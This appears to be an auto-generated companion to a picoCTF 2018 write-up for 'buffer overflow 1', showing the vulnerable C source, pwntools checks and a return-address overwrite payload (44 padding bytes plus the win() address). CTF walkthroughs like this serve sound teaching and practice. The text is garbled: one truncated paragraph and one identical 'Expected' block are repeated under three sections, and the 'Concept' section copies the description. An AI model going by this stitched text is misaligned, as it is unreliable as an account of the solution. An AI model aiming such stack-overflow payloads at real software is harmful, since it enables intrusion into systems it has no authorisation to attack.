# buffer overflow 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9AF2046554768227`
> Repository: PlatyPew/picoctf-2018-writeup
> Original path: Binary Exploitation/buffer overflow 1/README.md
> Source: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/buffer%20overflow%201/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Okay now you're cooking! This time can you overflow the buffer and return to the flag function in this program? You can find it in /problems/buffer-overflow-1_3_af8f83fb19a7e2c98e28e325e4cacf78 on the shell server. Source.

## Concept

Okay now you're cooking! This time can you overflow the buffer and return to the flag function in this program? You can find it in /problems/buffer-overflow-1_3_af8f83fb19a7e2c98e28e325e4cacf78 on the shell server. Source.

## Objective

Reproduce the documented solution for buffer overflow 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, pwntools, file

## Phases

### exploitation: Solution

Before looking at the source code, we can run the program first. Looks like it takes in an input, and jumps to an address. Let's look at the source code now. We can see that the address that it shows us is the return address, which should be the address of _main_. If we do a buffer overflow, we can take control of the return address, and let the program jump to wherever we want. In this case, we would like to jump to the _win_ function, which prints out the flag. Let's try spamming the program a

```bash
./vuln
Please enter your string:
AAAA
Okay, time to return... Fingers Crossed... Jumping to 0x80486b3
```

**Expected:** >>> from pwn import *
>>> vuln = ELF('./vuln')
[*] '/root/Desktop/picoCTF/Binary Exploitation/buffer overflow 1/solution/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
>>> p32(vuln.symbols['win']) # Get address of win function
'\xcb\x85\x04\x08'
>>> 'A' * 44 + '\xcb\x85\x04\x08'
'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xcb\x85\x04\x08'

### exploitation: Solution (command 2)

Before looking at the source code, we can run the program first. Looks like it takes in an input, and jumps to an address. Let's look at the source code now. We can see that the address that it shows us is the return address, which should be the address of _main_. If we do a buffer overflow, we can take control of the return address, and let the program jump to wherever we want. In this case, we would like to jump to the _win_ function, which prints out the flag. Let's try spamming the program a

```c
// Imports here...
#define BUFSIZE 32
#define FLAGSIZE 64

void win() {
	char buf[FLAGSIZE];
	FILE *f = fopen("flag.txt","r");
	// Reading flag file
	printf(buf);
}

void vuln(){
	char buf[BUFSIZE];
	gets(buf);

	printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\n", get_return_address());
}

int main(int argc, char **argv){
	// Unimportant stuff
	puts("Please enter your string: ");
	vuln();
	return 0;
}
```

**Expected:** >>> from pwn import *
>>> vuln = ELF('./vuln')
[*] '/root/Desktop/picoCTF/Binary Exploitation/buffer overflow 1/solution/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
>>> p32(vuln.symbols['win']) # Get address of win function
'\xcb\x85\x04\x08'
>>> 'A' * 44 + '\xcb\x85\x04\x08'
'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xcb\x85\x04\x08'

### exploitation: Solution (command 3)

Before looking at the source code, we can run the program first. Looks like it takes in an input, and jumps to an address. Let's look at the source code now. We can see that the address that it shows us is the return address, which should be the address of _main_. If we do a buffer overflow, we can take control of the return address, and let the program jump to wherever we want. In this case, we would like to jump to the _win_ function, which prints out the flag. Let's try spamming the program a

```bash
./vuln
Please enter your string:
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Okay, time to return... Fingers Crossed... Jumping to 0x41414141
Segmentation fault
```

**Expected:** >>> from pwn import *
>>> vuln = ELF('./vuln')
[*] '/root/Desktop/picoCTF/Binary Exploitation/buffer overflow 1/solution/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
>>> p32(vuln.symbols['win']) # Get address of win function
'\xcb\x85\x04\x08'
>>> 'A' * 44 + '\xcb\x85\x04\x08'
'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xcb\x85\x04\x08'

## Source

- Repository: `PlatyPew/picoctf-2018-writeup`
- Path: `Binary Exploitation/buffer overflow 1/README.md`
- Commit: `ad54bf8c5fc919c35f93be749184c78db6deb7ef`
- URL: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/buffer%20overflow%201/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
